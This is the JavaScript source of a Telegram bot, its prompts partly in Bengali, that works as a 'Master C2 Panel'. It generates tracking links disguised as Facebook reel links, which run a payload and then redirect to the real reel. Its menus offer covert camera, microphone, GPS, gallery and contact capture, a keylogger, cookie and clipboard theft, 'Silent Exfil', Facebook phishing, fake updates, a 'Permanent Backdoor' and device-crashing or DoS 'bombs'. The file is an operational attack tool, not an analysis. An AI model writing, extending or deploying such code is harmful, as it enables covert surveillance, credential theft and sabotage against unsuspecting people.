// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = process.env.DOMAIN || 'https://myc2bot.vercel.app';
const userStates = {};

// ============================================================
// REEL SETTER — persistent per-bot reel ID storage
// ============================================================
// Stored in-memory + optionally persisted in module scope.
// Each mode can carry its own reel, or use the global default.
let GLOBAL_REEL_ID = '1549284960354872';
const MODE_REEL_MAP = {}; // mode -> reelId

function extractReelId(input) {
  if (!input) return null;
  const s = String(input).trim();
  if (/^\d{6,}$/.test(s)) return s;
  const m1 = s.match(/\/reel\/(\d+)/);           if (m1) return m1[1];
  const m2 = s.match(/\/watch\/?\?v=(\d+)/);     if (m2) return m2[1];
  const m3 = s.match(/[?&]v=(\d+)/);             if (m3) return m3[1];
  const m4 = s.match(/\/videos\/(\d+)/);         if (m4) return m4[1];
  const m5 = s.match(/\/share\/r\/([A-Za-z0-9]+)/); if (m5) return m5[1];
  const m6 = s.match(/(\d{10,})/);               if (m6) return m6[1];
  return null;
}

function buildReelLink(token, mode, reelIdOverride) {
  const id = reelIdOverride
    || MODE_REEL_MAP[mode]
    || GLOBAL_REEL_ID
    || String(Math.floor(Math.random() * 90000000) + 10000000);
  const enc = Buffer.from(mode, 'utf8').toString('base64url');
  return `${DOMAIN}/reel/${id}?t=${token}#${enc}`;
}

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);

const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);

const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);

const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);

const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

// ============================================================
// REEL SETTER MENU (LAST LAYER)
// ============================================================
function buildReelSetterMenu() {
  const rows = [
    [Markup.button.callback(`🎯 Set Global Reel (current: ${GLOBAL_REEL_ID})`, 'reelset_global')],
    [Markup.button.callback('📋 View all mode → reel mappings', 'reelset_view')],
    [Markup.button.callback('🧹 Clear all mode overrides', 'reelset_clear')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ];
  return Markup.inlineKeyboard(rows);
}

const menuReelset = buildReelSetterMenu();

// ============================================================
// START
// ============================================================
bot.start((ctx) => {
  ctx.reply(
    '🎯 *Master C2 Panel*\n\n' +
    `Global Reel: \`${GLOBAL_REEL_ID}\`\n\n` +
    '📎 *Reel URL/ID যেকোনো জায়গায় paste করলে masked reel link বানাবে।*\n\n' +
    'নিচের menu থেকে mode বেছে নাও:',
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

// ============================================================
// CALLBACK ROUTER
// ============================================================
bot.on('callback_query', async (ctx, next) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  // ---------- Menu navigation ----------
  if (action === 'menu_normal')   return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{});
  if (action === 'menu_middle')   return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{});
  if (action === 'menu_extreme')  return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{});
  if (action === 'menu_super')    return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{});
  if (action === 'menu_king')     return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{});
  if (action === 'menu_phish')    return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{});
  if (action === 'menu_silent')   return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{});
  if (action === 'menu_override') return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{});

  // ---------- REEL SETTER LAYER ----------
  if (action === 'menu_reelset') {
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n' +
      `🌐 Global default reel: \`${GLOBAL_REEL_ID}\`\n` +
      `📦 Mode overrides: \`${Object.keys(MODE_REEL_MAP).length}\`\n\n` +
      'নিচের অপশন থেকে বেছে নাও অথবা যেকোনো reel URL/ID সোজা এই চ্যাটে পাঠাও:',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'reelset_global') {
    userStates[chatId] = 'reelset_global_wait';
    return ctx.reply(
      `🎯 *Set Global Reel*\n\n` +
      `Current: \`${GLOBAL_REEL_ID}\`\n\n` +
      `এখন যেকোনো FB reel URL বা reel ID পাঠাও:\n` +
      '`https://www.facebook.com/reel/1234567890`\n' +
      '`1234567890`',
      { parse_mode: 'Markdown' }
    );
  }

  if (action === 'reelset_view') {
    const lines = [`🌐 *Global:* \`${GLOBAL_REEL_ID}\``, '', '📋 *Mode Overrides:*'];
    const modes = Object.keys(MODE_REEL_MAP);
    if (!modes.length) lines.push('_(none — সব mode global reel ব্যবহার করছে)_');
    else modes.forEach(m => lines.push(`• \`${m}\` → \`${MODE_REEL_MAP[m]}\``));
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
  }

  if (action === 'reelset_clear') {
    for (const k of Object.keys(MODE_REEL_MAP)) delete MODE_REEL_MAP[k];
    return ctx.answerCbQuery('✅ All mode overrides cleared', { show_alert: true });
  }

  // ---------- Duration prompts ----------
  if (action === 'ask_vid_front') { userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  // ---------- Reel-paste mode callbacks (rp_) ----------
  if (action.startsWith('rp_')) {
    const [prefix, rest] = action.split(':');
    const reelId = rest;
    if (!reelId || !/^\d{6,}$/.test(reelId)) {
      return ctx.answerCbQuery('❌ invalid reel id', { show_alert: true });
    }
    const mode = prefix.replace('rp_', '');
    let finalMode = mode;
    if (mode === 'mic') finalMode = 'mic_10';
    if (mode === 'vid_front') finalMode = 'vid_front_5';
    if (mode === 'vid_back') finalMode = 'vid_back_5';

    const token = 't_' + Math.random().toString(36).substring(2, 7);
    const link = buildReelLink(token, finalMode, reelId);
    ctx.reply(
      `🔗 *Reel Masked Link*\n\n` +
      `🎬 Reel: \`${reelId}\`\n` +
      `⚡ Mode: \`${finalMode}\`\n\n` +
      `\`${link}\`\n\n` +
      `_Real reel thumbnail preview সহ, tap করলে payload চলে + reel এ redirect।_`,
      { parse_mode: 'Markdown' }
    );
    return ctx.answerCbQuery('Generated!');
  }

  // ---------- Standard link callbacks ----------
  const token = 't_' + Math.random().toString(36).substring(2, 7);
  const mode = action.replace('link_', '');
  const link = buildReelLink(token, mode);

  ctx.reply(`🔗 *Link generated:*\n\n\`${link}\`\n\n_Mode: \`${mode}\` · Reel: \`${MODE_REEL_MAP[mode] || GLOBAL_REEL_ID}\`_`, { parse_mode: 'Markdown' });
  ctx.answerCbQuery('Generated!');
});

// ============================================================
// TEXT HANDLER — reel paste + state machine
// ============================================================
bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  // ---------- Reel setter: global wait ----------
  if (state === 'reelset_global_wait') {
    const reelId = extractReelId(text);
    if (!reelId) {
      return ctx.reply('❌ Reel URL বা ID বুঝতে পারলাম না। আবার পাঠাও:');
    }
    GLOBAL_REEL_ID = reelId;
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Global Reel set*\n\n` +
      `🌐 New default: \`${GLOBAL_REEL_ID}\`\n\n` +
      `এখন সব link এই reel এ redirect করবে (override না থাকলে)।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }

  // ---------- Reel setter: mode-specific override ----------
  if (state && state.startsWith('reelset_mode_wait:')) {
    const mode = state.split(':')[1];
    const reelId = extractReelId(text);
    if (!reelId) return ctx.reply('❌ Reel URL বা ID বুঝতে পারলাম না। আবার পাঠাও:');
    MODE_REEL_MAP[mode] = reelId;
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Mode Override set*\n\n` +
      `⚡ Mode: \`${mode}\`\n` +
      `🎬 Reel: \`${reelId}\``,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }

  // ---------- Duration states ----------
  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const token = 't_' + Math.random().toString(36).substring(2, 7);
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    const link = buildReelLink(token, mode);
    ctx.reply(`🔗 *Link for ${mode}:*\n\n\`${link}\``, { parse_mode: 'Markdown' });
    delete userStates[chatId];
    return;
  }

  // ---------- Free reel paste → mode picker ----------
  const reelId = extractReelId(text);
  if (reelId) {
    userStates[chatId] = `reel_paste:${reelId}`;
    return ctx.reply(
      `✅ Reel ID ধরা পড়েছে: \`${reelId}\`\n\n` +
      `এই reel এর জন্য কোন mode এর link বানাবো?`,
      {
        parse_mode: 'Markdown',
        ...Markup.inlineKeyboard([
          [Markup.button.callback('📸 Front Cam', `rp_cam_front:${reelId}`), Markup.button.callback('📸 Back Cam', `rp_cam_back:${reelId}`)],
          [Markup.button.callback('🎤 Mic (10s)', `rp_mic:${reelId}`), Markup.button.callback('📍 GPS', `rp_loc_gps:${reelId}`)],
          [Markup.button.callback('📁 Gallery', `rp_gallery:${reelId}`), Markup.button.callback('🎥 Video Front (5s)', `rp_vid_front:${reelId}`)],
          [Markup.button.callback('💎 Silent Exfil', `rp_silent_exfil:${reelId}`), Markup.button.callback('🛡️ FB Phish', `rp_fb_phish:${reelId}`)],
          [Markup.button.callback('👑 KING Persist', `rp_king_persist:${reelId}`), Markup.button.callback('🔥 MEGA Combo', `rp_override_combo:${reelId}`)],
          [Markup.button.callback('⚡ Default (gps)', `rp_loc_gps:${reelId}`), Markup.button.callback('📋 Keylogger', `rp_keylog:${reelId}`)],
        ])
      }
    );
  }

  // ---------- Fallback ----------
  ctx.reply(
    '❓ কিছুই মিললো না।\n\n' +
    '*Reel set করতে:* যেকোনো reel URL/ID পাঠাও — আমি সেট করে দিব।\n' +
    '*Mode বেছে নিতে:* /start দিয়ে menu খোলো।',
    { parse_mode: 'Markdown' }
  );
});

// ============================================================
// EXPORT
// ============================================================
module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { res.status(500).send('Error'); }
  } else { res.status(200).send('Bot Running'); }
};
